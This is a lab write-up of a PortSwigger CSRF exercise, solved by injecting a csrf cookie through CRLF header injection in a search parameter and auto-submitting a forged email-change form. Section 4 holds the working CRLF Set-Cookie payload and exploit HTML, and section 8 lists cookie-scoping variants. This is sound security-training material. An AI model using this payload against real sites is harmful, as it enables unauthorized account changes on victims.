# LAB: CSRF where token is duplicated in cookie

|                             |                                                                                                                                 |
| --------------------------- | ------------------------------------------------------------------------------------------------------------------------------ |
| **Topic**                   | Cross-site request forgery (CSRF)                                                                                              |
| **Difficulty**              | Practitioner                                                                                                                   |
| **Date**                    | 2026-12-04                                                                                                                     |
| **Time**                    |                       ~35                                                                                                          |
| **Solved without solution** | yes                                                                                                                             |
| **Link**                    | [lab-token-duplicated-in-cookie](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-duplicated-in-cookie) |

## 1. Objective

Exploit a Double Submit Cookie anti-CSRF implementation flaw where the server verifies that the `csrf` parameter in the request body matches the value of a `csrf` cookie, but fails to maintain server-side token state. The vulnerability is exploited by leveraging an HTTP header injection (cookie injection) flaw to set an arbitrary `csrf` cookie in the victim's browser and submitting a matching `csrf` parameter in the forged request.

## 2. Surface

- State-changing endpoint: Email change functionality (`POST /my-account/change-email`).
- Secondary injection vector: Endpoint reflecting user input into response headers (e.g., search or redirection query parameter allowing `Set-Cookie` injection via CRLF `%0d%0a`).
- Defensive controls: Double Submit Cookie pattern (server checks if POST `csrf` parameter matches cookie `csrf`).

## 3. Hypothesis

If the server relies purely on matching the submitted `csrf` form parameter against a `csrf` cookie without verifying server-side session ownership of the token, an attacker can generate any pseudo-random string, inject it as a `csrf` cookie into the victim's browser using a cookie-setting vulnerability, and submit a matching `csrf` body parameter in the CSRF form payload.

## 4. Payload that worked

Request
```http
GET /exploit HTTP/2
Host: exploit-<host>.exploit-server.net
Cache-Control: max-age=0
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Sec-Ch-Ua: "Not:A-Brand";v="8", "Chromium";v="156"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Referer: https://exploit-<host>.exploit-server.net/
Accept-Encoding: gzip, deflate, br
Priority: u=0, i
---
GET /?search=test%0d%0aSet-Cookie:%20csrf=test%3b%20Secure%3b%20Path=%2f%3b%20SameSite=None HTTP/2
Host: <host>.web-security-academy.net
Cookie: session=sess
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-US,en;q=0.9
Sec-Ch-Ua: "Not:A-Brand";v="8", "Chromium";v="156"
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Sec-Ch-Ua-Mobile: ?0
Accept: image/jxl,image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: no-cors
Sec-Fetch-Dest: image
Sec-Fetch-Storage-Access: active
Referer: https://exploit-<host>.exploit-server.net/
Accept-Encoding: gzip, deflate, br
Priority: u=2, i
---
POST /my-account/change-email HTTP/2
Host: <host>.web-security-academy.net
Cookie: session=sess; csrf=test
Content-Length: 41
Cache-Control: max-age=0
Sec-Ch-Ua: "Not:A-Brand";v="8", "Chromium";v="156"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Origin: https://exploit-<host>.exploit-server.net
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: navigate
Sec-Fetch-Dest: document
Referer: https://exploit-<host>.exploit-server.net/
Accept-Encoding: gzip, deflate, br
Priority: u=0, i

email=wiener2%40normal-user.net&csrf=test
```
Response
```http
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
Server: Academy Exploit Server
Content-Length: 475

    <form action="https://<host>.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="wiener2@normal-user.net">
<input required="" type="hidden" name="csrf" value="test">

</form>

<img src="https://<host>.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=test%3b%20Secure%3b%20Path=%2f%3b%20SameSite=None"
     onerror="document.forms[0].submit()">
---
HTTP/2 200 OK
Set-Cookie: LastSearchTerm=test
Set-Cookie: csrf=test; Secure; Path=/; SameSite=None; Secure; HttpOnly
Content-Type: text/html; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 6457
---
HTTP/2 302 Found
Location: /my-account?id=wiener
X-Frame-Options: SAMEORIGIN
Content-Length: 0
```

## 5. Why it works

1. **Stateless Double Submit Cookie Vulnerability:** The server relies entirely on the Double Submit Cookie pattern, validating that the submitted `csrf` form parameter matches the value in the `csrf` cookie without maintaining server-side state or verifying session ownership.
2. **HTTP Header Injection & Cookie Forcing:** The search endpoint fails to sanitize CRLF characters (`%0d%0a`), allowing header injection to set an arbitrary `csrf` cookie (`Set-Cookie: csrf=fake; Path=/`). 
3. **Global Scope Enforcement via `Path=/`:** Specifying the `Path=/` attribute ensures that the injected cookie applies domain-wide rather than being scoped exclusively to the path of the reflecting search endpoint (e.g., `/`), guaranteeing that the victim's browser sends the forged `csrf` cookie during the subsequent `POST` request to `/my-account/change-email`.
4. **Automated Submission via Error Handler:** Placing the CRLF payload inside an `<img>` tag forces the browser to issue the GET request and store the cookie. The resulting `onerror` callback triggers `document.forms[0].submit()`, sending the form with a matching `csrf` body parameter.

## 6. What I tried that failed

- Setting the injected cookie without the `Path=/` attribute failed because the browser scoped the injected `csrf` cookie only to the search endpoint directory. When the form submitted to `/my-account/change-email`, the browser did not send the injected cookie, causing a mismatch with the form's `csrf` parameter.
- Attempting to set `document.cookie` directly via client-side JavaScript failed due to Same-Origin Policy (SOP) restrictions preventing cross-origin script execution.

## 7. In a real target (bounty translation)

- Where it shows up: Stateless applications or microservices relying on the Double Submit Cookie pattern for CSRF defense without enforcing `SameSite=Strict` or server-side session mapping, combined with CRLF or subdomain cookie-tossing flaws.
- Quick detection: Testing whether changing both the `csrf` cookie and the `csrf` POST parameter to the same arbitrary string (e.g., `csrf=test` in both places) allows the request to succeed.
- Impact: Complete CSRF defense bypass, allowing unauthorized state-changing actions on victim accounts.
- In the report: Demonstrate the stateless token matching flaw, explain how cookie manipulation enables the bypass, and recommend using encrypted/signed tokens or strict session-bound synchronizer tokens alongside proper input sanitization to block header injection.

## 8. Bypass / variants noticed

- Explicitly scoping injected cookies with `Path=/` or `Domain=.target.com` to override existing session/CSRF cookies across different sub-paths and subdomains.
- Combining cookie injection with HTTP Parameter Pollution (HPP) when header injection vector endpoints accept multiple parameter instances.
  
## 9. Takeaway

The naive Double Submit Cookie pattern is vulnerable if an attacker can manipulate domain cookies through header injection or subdomain control. Robust CSRF mitigation requires server-side token binding or cryptographically signed tokens tied to authenticated sessions.
